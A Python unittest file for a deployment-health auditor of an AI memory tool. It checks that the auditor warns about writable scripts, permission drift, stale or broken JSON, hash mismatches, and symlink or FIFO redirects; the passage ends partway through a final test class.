#!/usr/bin/env python3
"""memory_audit.py deployment-health tests — temp home only."""
import contextlib
import importlib.util
import io
import json
import re
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
spec = importlib.util.spec_from_file_location(
    "memory_audit", REPO / "tools" / "memory_audit.py")
audit_mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(audit_mod)


def overwrite(path, text, mode=None):
    """改写测试夹具文件；目标若为只读部署文件先恢复可写，写完恢复原权限。

    deploy_all 会把部署脚本 chmod 0o444，Linux 上直接 write_text
    会抛 PermissionError；恢复原权限（默认保留原 mode）可避免测试
    夹具残留 0o644 触发 audit 的 not-read-only 警告。
    """
    original_mode = None
    if path.exists() or path.is_symlink():
        original_mode = path.stat().st_mode & 0o777
        path.chmod(0o644)
    path.write_text(text, encoding="utf8")
    target_mode = mode if mode is not None else original_mode
    if target_mode is not None:
        path.chmod(target_mode)


def deploy_all(home):
    """Every deployed file audit checks for existence (7 tools +
    skill + 5 hook scripts), plus 700 on memory-tools."""
    for deployed_rel, _repo_rel in audit_mod.DEPLOYED_PAIRS:
        path = home / deployed_rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if not path.exists():
            path.write_text("# deployed\n")
        if deployed_rel.endswith((".py", ".sh")):
            path.chmod(0o444)
    (home / "workspace/memory-tools").chmod(0o700)

def canonical_definition(hook_id):
    """Exact GUIDE-registry definition (id/poll/timeout/prompt/
    script_path): audit warns on any drift from this shape."""
    guide = (REPO / "GUIDE.zh-CN.md").read_text(encoding="utf8")
    prompt = re.search(
        rf"`{hook_id}`：\n\n```text\n(.*?)\n```", guide, re.S).group(1)
    poll, timeout = audit_mod.HOOK_EXPECTED[hook_id]
    return {"id": hook_id, "enabled": True,
            "script_path": f"~/hooks/scripts/{hook_id}.sh",
            "prompt": prompt,
            "poll_interval_secs": poll,
            "script_timeout_secs": timeout,
            "delivery": [{"surface": "main"}]}


def write_definitions(home):
    definitions = home / "hooks/definitions"
    definitions.mkdir(parents=True, exist_ok=True)
    for hook_id in audit_mod.HOOK_IDS:
        (definitions / f"{hook_id}.json").write_text(
            json.dumps(canonical_definition(hook_id)))


class AuditHealthFixture:
    """setUp/tearDown only; not a TestCase so subclasses do not
    re-run parent tests."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        # home is a SUBDIR of tmp: Path(self.tmp.name)/"outside*"
        # fixtures are then truly outside home. (home == tmp root
        # put every "outside" fixture inside home, so escape-home
        # behaviour was never actually exercised.)
        self.home = Path(self.tmp.name) / "home"
        (self.home / "memory/topics").mkdir(parents=True)
        (self.home / "memory/topics/a.md").write_text("# a\n")
        (self.home / "MEMORY.md").write_text(
            "# MEMORY.md\nintro\nmore\nmore\n"
            "| scene | ~/memory/topics/a.md |\n")
        tools = self.home / "workspace/memory-tools"
        tools.mkdir(parents=True)
        now = datetime.now(timezone.utc)
        (tools / "memory-snapshot.json").write_text(json.dumps(
            {"capturedAt": now.isoformat().replace("+00:00", "Z"),
             "files": []}))
        (tools / "memory-snapshot.json").chmod(0o600)
        (tools / "restriction-whitelist.json").write_text(
            json.dumps({"count": 0, "hashes": []}))
        (tools / "pending-push.json").write_text(
            json.dumps({"count": 0, "ids": []}))
        write_definitions(self.home)
        (tools / "scheme-version.json").write_text(json.dumps({
            "version": 1, "commit": "a" * 40,
            "deployedAt": "2026-12-29T00:00:00+08:00",
            "source": "clone",
            "repoDir": "~/workspace/muse-layered-memory"}))
        deploy_all(self.home)

    def tearDown(self):
        self.tmp.cleanup()


class AuditHealthTest(AuditHealthFixture, unittest.TestCase):
    def test_clean_without_repo_downgrades_hash_skip(self):
        # No clone: existence is verified, hash comparison is
        # skipped and the conclusion downgraded with an explicit
        # WARNING — never a silent health pass.
        warnings, notes = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertEqual(warnings, [])
        self.assertTrue(any(n.startswith("WARNING:")
                            and "hash check skipped" in n
                            and "not a health pass" in n
                            for n in notes), notes)
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            rc = audit_mod.main(["--home", str(self.home),
                                 "--repo", str(self.home / "no-repo")])
        self.assertEqual(rc, 2)
        self.assertIn("DEGRADED:", out.getvalue())
        self.assertNotIn("deployment health checks pass",
                         out.getvalue())

    def test_stamp_repo_dir_tilde_follows_home_override(self):
        # repoDir "~/..." expands against --home, not process
        # $HOME: archive source under this home is found (hash
        # check runs, no degraded skip) despite a residual HOME.
        import os
        from unittest import mock
        repo = self.home / "workspace/muse-layered-memory-aaaaaaaaaaaa"
        for deployed_rel, repo_rel in audit_mod.DEPLOYED_PAIRS:
            src = repo / repo_rel
            src.parent.mkdir(parents=True, exist_ok=True)
            src.write_text((self.home / deployed_rel).read_text())
        tools = self.home / "workspace/memory-tools"
        (tools / "scheme-version.json").write_text(json.dumps({
            "version": 1, "commit": "a" * 40,
            "deployedAt": "2026-12-28T00:00:00Z", "source": "archive",
            "repoDir": "~/workspace/muse-layered-memory-aaaaaaaaaaaa"}))
        out = io.StringIO()
        with mock.patch.dict(os.environ,
                             {"HOME": "/nonexistent/residual"}):
            os.environ.pop("MEMORY_REPO_DIR", None)
            os.environ.pop("MEMORY_TOOLS_HOME", None)
            with contextlib.redirect_stdout(out):
                rc = audit_mod.main(["--home", str(self.home)])
        self.assertEqual(rc, 0, out.getvalue())
        self.assertIn("deployment health checks pass", out.getvalue())

    def _matching_repo(self, repo):
        for deployed_rel, repo_rel in audit_mod.DEPLOYED_PAIRS:
            src = repo / repo_rel
            src.parent.mkdir(parents=True, exist_ok=True)
            src.write_text((self.home / deployed_rel).read_text())

    def test_repo_relative_resolves_under_home_not_cwd(self):
        # --repo relative path baseline is --home, never CWD:
        # run from an unrelated cwd, repo under home still found.
        import os
        from unittest import mock
        self._matching_repo(self.home / "workspace/rel-repo")
        out = io.StringIO()
        with mock.patch.dict(os.environ, {}):
            os.environ.pop("MEMORY_REPO_DIR", None)
            os.environ.pop("MEMORY_TOOLS_HOME", None)
            cwd = os.getcwd()
            os.chdir("/")
            try:
                with contextlib.redirect_stdout(out):
                    rc = audit_mod.main(
                        ["--home", str(self.home),
                         "--repo", "workspace/rel-repo"])
            finally:
                os.chdir(cwd)
        self.assertEqual(rc, 0, out.getvalue())

    def test_stamp_symlink_and_tilde_user_not_followed(self):
        # Unified stamp acceptance: symlink stamp is no stamp
        # (fallback clone absent -> degraded), and repoDir
        # "~root/..." is relative under home, never expanded.
        import os
        from unittest import mock
        self._matching_repo(
            self.home / "workspace/muse-layered-memory-aaaaaaaaaaaa")
        tools = self.home / "workspace/memory-tools"
        real = tools / "real-stamp.json"
        real.write_text(json.dumps({
            "version": 1, "commit": "a" * 40,
            "repoDir": "~/workspace/muse-layered-memory-aaaaaaaaaaaa"}))
        (tools / "scheme-version.json").unlink()
        (tools / "scheme-version.json").symlink_to(real)
        out = io.StringIO()
        with mock.patch.dict(os.environ, {}):
            os.environ.pop("MEMORY_REPO_DIR", None)
            os.environ.pop("MEMORY_TOOLS_HOME", None)
            with contextlib.redirect_stdout(out):
                rc = audit_mod.main(["--home", str(self.home)])
        self.assertEqual(rc, 2, out.getvalue())  # degraded, not pass
        # ~user repoDir: plain relative path under home, never
        # expanduser. Discriminating fixture: a matching repo at
        # the LITERAL home/~root/... path passes (rc 0); an
        # expanduser regression would resolve to /root/... (absent
        # -> degraded rc 2) and fail this assertion. (The old
        # fixture had no repo at either location, so both
        # behaviours degraded and the test could not tell them
        # apart.)
        self._matching_repo(
            self.home / "~root/workspace/muse-layered-memory-aaaaaaaaaaaa")
        (tools / "scheme-version.json").unlink()
        (tools / "scheme-version.json").write_text(json.dumps({
            "version": 1, "commit": "a" * 40,
            "deployedAt": "2026-12-29T00:00:00+08:00",
            "source": "clone",
            "repoDir": "~root/workspace/muse-layered-memory-aaaaaaaaaaaa"}))
        out = io.StringIO()
        with mock.patch.dict(os.environ, {}):
            os.environ.pop("MEMORY_REPO_DIR", None)
            os.environ.pop("MEMORY_TOOLS_HOME", None)
            with contextlib.redirect_stdout(out):
                rc = audit_mod.main(["--home", str(self.home)])
        self.assertEqual(rc, 0, out.getvalue())

    def test_nonregular_stamp_not_opened_falls_back_default(self):
        # FIFO/directory stamp: S_ISREG on the lstat rejects it
        # without open() (opening a FIFO would block forever).
        # Treated as no stamp -> default clone path (hash checks
        # run) but stamp invalid = degraded rc 2, never clean.
        # Run in a subprocess
        # with a timeout so a regression fails instead of hanging
        # the suite.
        import os
        import subprocess
        import sys
        self._matching_repo(self.home / "workspace/muse-layered-memory")
        tools = self.home / "workspace/memory-tools"
        stamp = tools / "scheme-version.json"
        stamp.unlink()
        env = {k: v for k, v in os.environ.items()
               if not k.startswith("MEMORY_")}
        for kind in ("fifo", "dir"):
            if kind == "fifo":
                os.mkfifo(stamp)
            else:
                stamp.mkdir()
            try:
                proc = subprocess.run(
                    [sys.executable, str(REPO / "tools/memory_audit.py"),
                     "--home", str(self.home)],
                    capture_output=True, text=True, env=env, timeout=20)
            finally:
                if kind == "fifo":
                    stamp.unlink()
                else:
                    stamp.rmdir()
            self.assertEqual(proc.returncode, 2,
                             f"{kind}: {proc.stdout} {proc.stderr}")
            self.assertIn("deploy stamp", proc.stdout)

    def test_writable_deployed_script_warns_444(self):
        # 444 is the hard seal against stale-snapshot bulk
        # write-back: any writable deployed hook/tool script
        # (incl. "-2" registration copies) warns.
        tool = self.home / "workspace/memory-tools/memory_audit.py"
        tool.chmod(0o660)
        variant = (self.home
                   / "hooks/scripts/memory-snapshot-daily-2.sh")
        variant.write_text("# deployed\n")
        variant.chmod(0o644)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("not read-only" in w and "660" in w
                            and "444" in w for w in warnings), warnings)
        self.assertTrue(any("memory-snapshot-daily-2.sh" in w
                            and "not read-only" in w
                            for w in warnings), warnings)
        tool.chmod(0o444)
        variant.chmod(0o444)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertEqual(warnings, [])

    def test_missing_hook_definition_warns(self):
        (self.home / "hooks/definitions/memory-snapshot-daily.json").unlink()
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("memory-snapshot-daily" in w for w in warnings))

    def test_stale_snapshot_and_bad_json_warn(self):
        tools = self.home / "workspace/memory-tools"
        old = datetime.now(timezone.utc) - timedelta(hours=30)
        (tools / "memory-snapshot.json").write_text(json.dumps(
            {"capturedAt": old.isoformat().replace("+00:00", "Z")}))
        (tools / "restriction-whitelist.json").write_text("{broken")
        (tools / "pending-push.json").write_text("{broken")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("stale" in w for w in warnings))
        self.assertTrue(any("whitelist" in w for w in warnings))
        self.assertTrue(any("pending-push" in w for w in warnings))

    def test_missing_whitelist_is_note_not_warning(self):
        (self.home / "workspace/memory-tools"
         / "restriction-whitelist.json").unlink()
        warnings, notes = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertEqual(warnings, [])
        self.assertTrue(any("restriction-whitelist.json absent" in n
                            for n in notes))

    def test_zero_whitelist_with_scan_exclusions_warns(self):
        # count=0 (fixture) + scan log showing past exclusions = wipe alarm
        logs = self.home / "hooks/logs"
        logs.mkdir(parents=True)
        (logs / "side-chat-memory-daily-cleanup.jsonl").write_text(
            json.dumps({"outcome": "silent",
                        "payload": {"excluded_whitelist": 78}}) + "\n")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("count=0" in w and "excluded_whitelist=78" in w
                            for w in warnings), warnings)

    def test_zero_whitelist_with_backup_entries_warns(self):
        backups = self.home / "workspace/memory-tools/backups"
        backups.mkdir(parents=True)
        (backups / "workspace__memory-tools__restriction-whitelist.json"
         ".20261226-000000-000001.pre-edit.bak").write_text(json.dumps(
            {"count": 78, "entries": [{"hash": "h"}] * 78}))
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("count=0" in w and "78 entries" in w
                            for w in warnings), warnings)

    def test_zero_whitelist_without_history_is_quiet(self):
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertEqual(warnings, [])

    def test_unparseable_whitelist_still_warns(self):
        (self.home / "workspace/memory-tools"
         / "restriction-whitelist.json").write_text("{broken")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("whitelist" in w and "unparseable" in w
                            for w in warnings))

    def test_missing_deployed_files_warn_without_repo(self):
        # Ordinary no-clone mode still checks existence of the
        # seven tools, the skill and the five hook scripts.
        for rel in ("workspace/memory-tools/evidence_log.py",
                    "workspace/custom-skills/memory-management/SKILL.md",
                    "hooks/scripts/memory-snapshot-daily.sh"):
            path = self.home / rel
            saved = path.read_text()
            path.unlink()
            warnings, _ = audit_mod.audit(self.home,
                                          self.home / "no-repo")
            self.assertTrue(
                any("deployed file missing" in w and rel in w
                    for w in warnings), (rel, warnings))
            path.write_text(saved)

    def test_hook_definition_owner_disabled_is_note_not_warning(self):
        # enabled=false is the legitimate owner disable (space hook
        # toggle writes exactly that): note only, audit stays clean.
        definition = (self.home
                      / "hooks/definitions/memory-snapshot-daily.json")
        disabled = canonical_definition("memory-snapshot-daily")
        disabled["enabled"] = False
        definition.write_text(json.dumps(disabled))
        warnings, notes = audit_mod.audit(self.home,
                                          self.home / "no-repo")
        self.assertEqual(warnings, [])
        self.assertTrue(any("disabled by owner" in n for n in notes),
                        notes)

    def test_hook_definition_unparseable_non_object_warn(self):
        definition = (self.home
                      / "hooks/definitions/memory-snapshot-daily.json")
        for payload, needle in (
                (json.dumps({"id": "x"}), "not enabled"),
                (json.dumps({"id": "x", "enabled": "yes"}),
                 "not enabled"),
                ("{broken", "unparseable"),
                ('["not", "an", "object"]', "not a JSON object"),
                ('"just a string"', "not a JSON object")):
            definition.write_text(payload)
            warnings, _ = audit_mod.audit(self.home,
                                          self.home / "no-repo")
            self.assertTrue(
                any("memory-snapshot-daily" in w and needle in w
                    for w in warnings), (payload, warnings))

    def test_future_snapshot_captured_at_warns(self):
        snap = self.home / "workspace/memory-tools/memory-snapshot.json"
        future = datetime.now(timezone.utc) + timedelta(hours=2)
        snap.write_text(json.dumps(
            {"capturedAt": future.isoformat().replace("+00:00", "Z"),
             "files": []}))
        snap.chmod(0o600)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("in the future" in w for w in warnings),
                        warnings)

    def test_private_directory_permissions_warn(self):
        tools = self.home / "workspace/memory-tools"
        backups = tools / "backups"
        backups.mkdir()
        backups.chmod(0o700)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertEqual(warnings, [])
        for directory in (tools, backups):
            # Exact 700: too-open (755) and missing owner bits
            # (500, no group/other access but unwritable) both warn.
            directory.chmod(0o500)
            warnings, _ = audit_mod.audit(self.home,
                                          self.home / "no-repo")
            self.assertTrue(
                any("directory permissions too open" in w
                    and "500" in w and "700" in w for w in warnings),
                (directory, warnings))
            directory.chmod(0o755)
            warnings, _ = audit_mod.audit(self.home,
                                          self.home / "no-repo")
            self.assertTrue(
                any("directory permissions too open" in w
                    and "700" in w for w in warnings),
                (directory, warnings))
            directory.chmod(0o700)

    def test_repo_missing_canonical_warns_not_skips_quietly(self):
        repo = self.home / "repo"
        (repo / "tools").mkdir(parents=True)
        (repo / "tools/memory_audit.py").write_text("# deployed\n")
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("hash check skipped, repo file absent" in w
                for w in warnings), warnings)

    def test_ts_spaces_copy_drift_warns_absent_and_same_ok(self):
        repo = self.home / "repo"
        (repo / "space/tools").mkdir(parents=True)
        (repo / "space/tools/collect_memory_snapshot.py").write_text(
            "# canonical\n")
        overwrite(self.home / "workspace/memory-tools"
                  / "collect_memory_snapshot.py", "# canonical\n")
        # Absent fallback copy: note only, no warning about it.
        warnings, notes = audit_mod.audit(self.home, repo)
        self.assertFalse(any("ts-spaces" in w for w in warnings), warnings)
        self.assertTrue(any("ts-spaces fallback copy absent" in n
                            for n in notes))
        # Present and identical: clean.
        ts = (self.home / "workspace/ts-spaces/memory-manager/tools")
        ts.mkdir(parents=True)
        (ts / "collect_memory_snapshot.py").write_text("# canonical\n")
        (ts / "collect_memory_snapshot.py").chmod(0o444)
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertFalse(any("ts-spaces" in w for w in warnings), warnings)
        # Present but drifted: warning naming the fallback copy.
        (ts / "collect_memory_snapshot.py").chmod(0o644)
        (ts / "collect_memory_snapshot.py").write_text("# stale\n")
        (ts / "collect_memory_snapshot.py").chmod(0o444)
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(any("ts-spaces fallback copy differs" in w
                            for w in warnings), warnings)
        # Repo absent: drift is still caught against the primary
        # memory-tools deployment.
        primary = (self.home / "workspace/memory-tools"
                   / "collect_memory_snapshot.py")
        overwrite(primary, "# canonical\n")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("ts-spaces fallback copy differs" in w
                            for w in warnings), warnings)

    def test_sha256_file_bounded_no_follow(self):
        import os
        target = self.home / "target.py"
        target.write_text("# x\n")
        link = self.home / "link.py"
        link.symlink_to(target)
        with self.assertRaises(OSError):
            audit_mod.sha256_file(link)
        fifo = self.home / "fifo.py"
        os.mkfifo(fifo)
        # O_NONBLOCK + fstat: raises instead of blocking forever.
        with self.assertRaises(ValueError):
            audit_mod.sha256_file(fifo)
        big = self.home / "big.py"
        with open(big, "wb") as fh:
            fh.truncate(audit_mod.SHA256_MAX_BYTES + 1)
        with self.assertRaises(ValueError):
            audit_mod.sha256_file(big)
        self.assertEqual(len(audit_mod.sha256_file(target)), 64)

    def test_canonical_symlink_and_escape_warn(self):
        # Canonical symlink to identical content: if followed it
        # would pass clean; it must warn and skip instead.
        repo = self.home / "repo"
        self._matching_repo(repo)
        canonical = repo / "tools/memory_audit.py"
        canonical.unlink()
        canonical.symlink_to(
            self.home / "workspace/memory-tools/memory_audit.py")
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("canonical" in w and "symlink" in w
                and "tools/memory_audit.py" in w
                for w in warnings), warnings)
        # Canonical under a symlinked subdir escaping the repo:
        # lstat is a regular file, realpath leaves the repo.
        canonical.unlink()
        (repo / "tools").rename(repo / "tools-real")
        outside = Path(self.tmp.name) / "outside-tools"
        self.assertFalse(outside.is_relative_to(self.home))
        outside.mkdir()
        (outside / "memory_audit.py").write_text("# deployed\n")
        (repo / "tools").symlink_to(outside,
                                    target_is_directory=True)
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("canonical" in w and "escapes" in w
                and "tools/memory_audit.py" in w
                for w in warnings), warnings)

    def test_skill_canonical_symlink_and_oversize_warn(self):
        # Skill branch: symlink canonical and oversize deployed
        # skill warn with no traceback (read_bounded raises are
        # caught, not propagated out of audit()).
        repo = self.home / "repo"
        self._matching_repo(repo)
        canonical = (repo
                     / "skills/memory-management/SKILL.md")
        canonical.unlink()
        canonical.symlink_to(
            self.home
            / "workspace/custom-skills/memory-management/SKILL.md")
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("canonical" in w and "symlink" in w
                and "SKILL.md" in w for w in warnings), warnings)
        canonical.unlink()
        canonical.write_text("# deployed\n")
        deployed = (self.home
                    / "workspace/custom-skills/memory-management"
                    / "SKILL.md")
        deployed.write_text("x" * 2_000_001)
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("deployed skill unreadable/oversize" in w
                for w in warnings), warnings)

    def test_read_bounded_fd_no_follow(self):
        # fd-based (O_NOFOLLOW|O_NONBLOCK + fstat): symlink and
        # FIFO raise instead of being followed / blocking, the
        # lstat-then-open TOCTOU swap has no window.
        import os
        target = self.home / "target.json"
        target.write_text("{}")
        self.assertEqual(audit_mod.read_bounded(target, 10), b"{}")
        link = self.home / "link.json"
        link.symlink_to(target)
        with self.assertRaises(OSError):
            audit_mod.read_bounded(link, 10)
        fifo = self.home / "fifo.json"
        os.mkfifo(fifo)
        with self.assertRaises(ValueError):
            audit_mod.read_bounded(fifo, 10)
        with self.assertRaises(ValueError):
            audit_mod.read_bounded(self.home / "memory", 10)
        big = self.home / "big.json"
        big.write_text("x" * 11)
        with self.assertRaises(ValueError):
            audit_mod.read_bounded(big, 10)

    def test_deployed_parent_symlink_warns(self):
        # Parent-directory redirect: memory-tools itself is a
        # symlink to a real dir outside home holding real 444
        # files. Final-component checks all pass; the parent
        # check must warn instead of auditing the redirect.
        import shutil
        tools = self.home / "workspace/memory-tools"
        outside = Path(self.tmp.name) / "outside-tools-dir"
        self.assertFalse(outside.is_relative_to(self.home))
        shutil.move(str(tools), str(outside))
        tools.symlink_to(outside, target_is_directory=True)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(
            any("symlinked parent" in w
                and "workspace/memory-tools/memory_audit.py" in w
                and "parent ~/workspace/memory-tools" in w
                for w in warnings), warnings)
        # hooks/scripts redirect: main scripts warn; absent
        # "-2" copies under the same parent stay fine.
        tools.unlink()
        shutil.move(str(outside), str(tools))
        scripts = self.home / "hooks/scripts"
        outside_scripts = Path(self.tmp.name) / "outside-scripts"
        shutil.move(str(scripts), str(outside_scripts))
        scripts.symlink_to(outside_scripts, target_is_directory=True)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(
            any("symlinked parent" in w
                and "hooks/scripts/memory-snapshot-daily.sh" in w
                for w in warnings), warnings)
        self.assertFalse(
            any("-2.sh" in w and "symlinked parent" in w
                for w in warnings), warnings)

    def test_skill_repo_oversize_attributed_to_repo(self):
        # Canonical-side failure must blame the repo file, not
        # the deployed skill (shared-try misattribution).
        repo = self.home / "repo"
        self._matching_repo(repo)
        canonical = repo / "skills/memory-management/SKILL.md"
        canonical.write_text("x" * 2_000_001)
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("repo skill unreadable/oversize" in w
                and "skills/memory-management/SKILL.md" in w
                for w in warnings), warnings)
        self.assertFalse(
            any("deployed skill unreadable/oversize" in w
                for w in warnings), warnings)

    def test_variant_and_ts_canonical_problems_warn(self):
        # -2 copy present but its canonical (main deployed, no
        # clone) missing: warn instead of silently skipping.
        variant = (self.home
                   / "hooks/scripts/memory-snapshot-daily-2.sh")
        variant.write_text("# deployed\n"); variant.chmod(0o444)
        (self.home / "hooks/scripts/memory-snapshot-daily.sh") \
            .unlink()
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(
            any("memory-snapshot-daily-2.sh" in w
                and "canonical absent" in w for w in warnings),
            warnings)
        # ts-spaces copy present, repo canonical a symlink:
        # warn, no silent fallback to the primary deployment.
        repo = self.home / "repo"
        (repo / "space/tools").mkdir(parents=True)
        (repo / "space/tools/collect_memory_snapshot.py") \
            .symlink_to(self.home / "workspace/memory-tools"
                        / "collect_memory_snapshot.py")
        ts = self.home / "workspace/ts-spaces/memory-manager/tools"
        ts.mkdir(parents=True)
        (ts / "collect_memory_snapshot.py").write_text("# deployed\n")
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(
            any("ts-spaces hash check skipped" in w
                and "symlink" in w for w in warnings), warnings)

    def test_scan_log_fifo_symlink_parent_warn_not_followed(self):
        # count=0 whitelist (fixture) triggers the scan-log wipe
        # check. FIFO log must not hang the audit; symlink log
        # and symlinked hooks/logs parent must warn, not be
        # followed for excluded_whitelist evidence.
        import os
        import subprocess
        import sys
        logs = self.home / "hooks/logs"
        logs.mkdir(parents=True)
        log_file = logs / "side-chat-memory-daily-cleanup.jsonl"
        os.mkfifo(log_file)
        env = {k: v for k, v in os.environ.items()
               if not k.startswith("MEMORY_")}
        try:
            proc = subprocess.run(
                [sys.executable, str(REPO / "tools/memory_audit.py"),
                 "--home", str(self.home),
                 "--repo", str(self.home / "no-repo")],
                capture_output=True, text=True, env=env, timeout=20)
        finally:
            log_file.unlink()
        self.assertEqual(proc.returncode, 1, proc.stdout)
        self.assertIn("scan log unreadable/untrusted", proc.stdout)
        # Symlink log pointing at evidence outside: warned, and
        # the target's excluded_whitelist is NOT read as proof.
        outside = Path(self.tmp.name) / "outside.jsonl"
        self.assertFalse(outside.is_relative_to(self.home))
        outside.write_text(json.dumps(
            {"payload": {"excluded_whitelist": 78}}) + "\n")
        log_file.symlink_to(outside)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("scan log unreadable/untrusted" in w
                            for w in warnings), warnings)
        self.assertFalse(any("excluded_whitelist=78" in w
                             for w in warnings), warnings)
        # Symlinked parent directory: same, via containment.
        log_file.unlink()
        logs.rmdir()
        outside_dir = Path(self.tmp.name) / "outside-logs"
        self.assertFalse(outside_dir.is_relative_to(self.home))
        outside_dir.mkdir()
        (outside_dir / "side-chat-memory-daily-cleanup.jsonl") \
            .write_text(json.dumps(
                {"payload": {"excluded_whitelist": 78}}) + "\n")
        logs.symlink_to(outside_dir, target_is_directory=True)
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("scan log unreadable/untrusted" in w
                            and "parent" in w for w in warnings),
                        warnings)
        self.assertFalse(any("excluded_whitelist=78" in w
                             for w in warnings), warnings)

    def test_deployed_differs_from_repo_warns(self):
        repo = self.home / "repo"
        (repo / "tools").mkdir(parents=True)
        (repo / "tools/memory_audit.py").write_text("# canonical\n")
        deployed = self.home / "workspace/memory-tools/memory_audit.py"
        overwrite(deployed, "# drifted\n")
        warnings, _ = audit_mod.audit(self.home, repo)
        self.assertTrue(any("differs from repo" in w for w in warnings))


class LayeredRoutingTest(unittest.TestCase):
    """MEMORY.md routes to index/topic files only, never detail layer."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        # home is a SUBDIR of tmp: Path(self.tmp.name)/"outside*"
        # fixtures are then truly outside home. (home == tmp root
        # put every "outside" fixture inside home, so escape-home
        # behaviour was never actually exercised.)
        self.home = Path(self.tmp.name) / "home"
        (self.home / "memory/topics").mkdir(parents=True)
        (self.home / "memory/topics/material-library.md").write_text("# lib\n")
        (self.home / "memory/materials").mkdir(parents=True)
        (self.home / "memory/materials/p-001.md").write_text("# P-001\n")
        (self.home / "memory/people").mkdir(parents=True)
        (self.home / "memory/people/INDEX.md").write_text("# idx\n")
        (self.home / "memory/people/someone.md").write_text("# s\n")
        tools = self.home / "workspace/memory-tools"
        tools.mkdir(parents=True)
        now = datetime.now(timezone.utc)
        (tools / "memory-snapshot.json").write_text(json.dumps(
            {"capturedAt": now.isoformat().replace("+00:00", "Z"),
             "files": []}))
        (tools / "memory-snapshot.json").chmod(0o600)
        write_definitions(self.home)
        (tools / "scheme-version.json").write_text(json.dumps({
            "version": 1, "commit": "a" * 40,
            "deployedAt": "2026-12-29T00:00:00+08:00",
            "source": "clone",
            "repoDir": "~/workspace/muse-layered-memory"}))
        deploy_all(self.home)

    def tearDown(self):
        self.tmp.cleanup()

    def write_memory(self, extra=""):
        (self.home / "MEMORY.md").write_text(
            "# MEMORY.md\nintro\nmore\nmore\n"
            "| 素材 | ~/memory/topics/material-library.md |\n"
            "| 人物 | ~/memory/people/INDEX.md |\n" + extra)

    def test_index_only_routing_clean(self):
        self.write_memory()
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertEqual(warnings, [])

    def test_detail_layer_route_warns(self):
        self.write_memory("| P-001 | ~/memory/materials/p-001.md |\n"
                          "| 某人 | ~/memory/people/someone.md |\n")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("detail-layer" in w and "p-001" in w
                            for w in warnings))
        self.assertTrue(any("detail-layer" in w and "someone" in w
                            for w in warnings))

    def test_duplicate_routing_warns(self):
        self.write_memory(
            "| 素材2 | ~/memory/topics/material-library.md |\n")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("duplicate routing" in w for w in warnings))


class PraiseMemoryAuditTest(AuditHealthFixture, unittest.TestCase):
    """praise-memory.json audit branches: absent=note, invalid /
    unparseable=warning, valid=silent. (Inherits the clean-home
    fixture; each test writes only the praise file.)"""

    def praise_path(self):
        return self.home / "workspace/memory-tools/praise-memory.json"

    def test_absent_is_note_not_warning(self):
        warnings, notes = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertFalse(any("praise-memory" in w for w in warnings))
        self.assertTrue(any("praise-memory.json absent" in n
                            for n in notes), notes)

    def test_valid_on_and_off_silent(self):
        for enabled in (True, False):
            self.praise_path().write_text(json.dumps(
                {"version": 1, "enabled": enabled,
                 "updatedAt": "2026-12-28T00:00:00Z"}))
            warnings, notes = audit_mod.audit(
                self.home, self.home / "no-repo")
            self.assertFalse(any("praise-memory" in w for w in warnings),
                             (enabled, warnings))
            self.assertFalse(any("praise-memory" in n for n in notes),
                             (enabled, notes))

    def test_invalid_shape_warns(self):
        for payload in ({"version": 2, "enabled": True},
                        {"version": True, "enabled": True},
                        {"version": 1, "enabled": "true"},
                        {"version": 1},
                        ["enabled"]):
            self.praise_path().write_text(json.dumps(payload))
            warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
            self.assertTrue(any("praise-memory.json invalid" in w
                                for w in warnings), (payload, warnings))

    def test_unparseable_warns(self):
        self.praise_path().write_text("{broken")
        warnings, _ = audit_mod.audit(self.home, self.home / "no-repo")
        self.assertTrue(any("praise-memory.json unparseable" in w
                            for w in warnings), warnings)


if __name__ == "__main__":
    unittest.main()


class DefinitionBypassTest(AuditHealthFixture, unittest.TestCase):
    def _rewrite(self, hook_id, mutate):
        path = self.home / f"hooks/definitions/{hook_id}.json"
        definition = canonical_definition(hook_id)
        mutate(definition)
